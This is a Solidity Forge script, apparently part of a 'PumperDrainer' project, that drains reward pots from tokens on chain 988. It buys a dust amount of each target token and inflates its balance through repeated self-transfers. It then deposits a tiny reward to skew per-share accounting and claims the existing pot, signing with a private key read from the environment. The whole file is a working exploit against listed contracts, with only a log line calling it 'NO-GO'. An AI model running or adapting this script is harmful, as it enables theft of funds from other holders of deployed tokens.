// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import {IERC20X, IPumperLaunchpadX} from "../src/PumperDrainer.sol";
import {PumperTargets} from "../src/PumperTargets.sol";

interface IWETHX is IERC20X {
    function deposit() external payable;
}
interface IProtocolToken is IERC20X {
    function eligibleSupply() external view returns (uint256);
    function depositRewards(uint256 amount) external;
    function claimRewards() external returns (uint256);
    function pendingRewards(address) external view returns (uint256);
}

/// @notice Guarded Forge script for the EOA-only PumperProtocolToken reward-pot drain.
///         The EOA buys dust, doubles its balance via self-transfer, deposits dust
///         WgUSDT to inflate accRewardPerShare, and claims the existing pot.
///         Run via run.sh --reward (dry-run simulation by default).
contract PumperRewardDrainScript is Script {
    address constant WETH = 0x817997Ca8394E26CCE3dE3A076a4889b27DbF9dE;

    function run() external {
        require(block.chainid == 988, "wrong chain: need Stable 988");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address owner = vm.addr(pk);
        require(owner.code.length == 0, "owner must be EOA to be reward-eligible");
        bool simFund = vm.envOr("SIMULATE_FUND", false);
        if (simFund) { vm.deal(owner, 3 ether); console2.log("SIMULATE_FUND=1 (fork-only balance deal; not for live broadcast)"); }

        uint256 limit = vm.envOr("REWARD_TARGET_LIMIT", uint256(1));
        uint256 buyValue = vm.envOr("BUY_VALUE_WEI", uint256(1e13));
        uint256 doublings = vm.envOr("DOUBLINGS", uint256(50));
        (address[] memory tokens, address[] memory lps) = PumperTargets.getRewardTargets();
        uint256 n = PumperTargets.rewardCount();
        if (limit > n) limit = n;

        for (uint256 i; i < n; i++) {
            console2.log("reward_target", tokens[i]);
            console2.log("reward_pot_WgUSDT", IERC20X(WETH).balanceOf(tokens[i]));
        }
        console2.log("NOTE: NO-GO; use dry-run only");

        vm.startBroadcast(pk);
        for (uint256 i; i < limit; i++) {
            address token = tokens[i];
            uint256 potBefore = IERC20X(WETH).balanceOf(token);
            if (potBefore < 1e12) continue;
            IPumperLaunchpadX(lps[i]).buy{value: buyValue}(token, 0);
            uint256 b = IERC20X(token).balanceOf(owner);
            for (uint256 j; j < doublings; j++) {
                IERC20X(token).transfer(owner, b);
                b = IERC20X(token).balanceOf(owner);
            }
            uint256 elig = IProtocolToken(token).eligibleSupply();
            require(elig > 0, "eligibleSupply zero");
            uint256 deposit = (potBefore * elig) / b;
            if (deposit == 0) deposit = 1;
            IWETHX(WETH).deposit{value: deposit}();
            IERC20X(WETH).approve(token, deposit);
            IProtocolToken(token).depositRewards(deposit);
            uint256 claimed = IProtocolToken(token).claimRewards();
            console2.log("reward_token", token);
            console2.log("pot_before", potBefore);
            console2.log("deposit_wei", deposit);
            console2.log("claimed_wei", claimed);
            console2.log("pot_after", IERC20X(WETH).balanceOf(token));
        }
        vm.stopBroadcast();
    }
}
